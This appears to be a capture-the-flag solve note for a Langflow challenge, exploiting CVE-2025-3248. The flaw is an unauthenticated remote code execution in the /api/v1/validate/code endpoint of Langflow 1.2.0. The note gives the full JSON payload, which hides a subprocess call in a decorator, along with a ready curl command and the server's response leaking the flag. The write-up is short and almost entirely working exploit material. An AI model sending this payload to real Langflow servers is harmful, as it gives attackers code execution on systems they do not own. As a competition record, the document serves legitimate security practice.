# langflow-old — SOLVED

Flag: `flag{langflow_old_bbcc68cb77}` (platform `yourScore` credited; challenge has 18 solves)

- Vuln: CVE-2025-3248, unauthenticated RCE in `POST /api/v1/validate/code` on Langflow 1.2.0. `validate_code()` exec()s each top-level FunctionDef, so a decorator expression runs arbitrary Python; the raised exception string is returned in the 200 body.
- Payload: `challenges/langflow-old/payloads/validate_code.json` -> `{"code": "@exec('raise Exception(__import__(\"subprocess\").check_output([\"/readflag\"]))')\ndef foo():\n    pass"}`
- Repro (remote): `./scripts/withinst.py langflow-old -- bash -c 'curl -s -X POST http://$HOST:$PORT/api/v1/validate/code -H "content-type: application/json" --data-binary @challenges/langflow-old/payloads/validate_code.json'`
- Remote output (2026-11-28T11:19:06Z, no auth): `{"imports":{"errors":[]},"function":{"errors":["b'flag{langflow_old_bbcc68cb77}\\n'"]}}`; negative control (benign code) returned empty errors. Submit: 200 goodFlag at 11:18, 409 already-solved on replay.
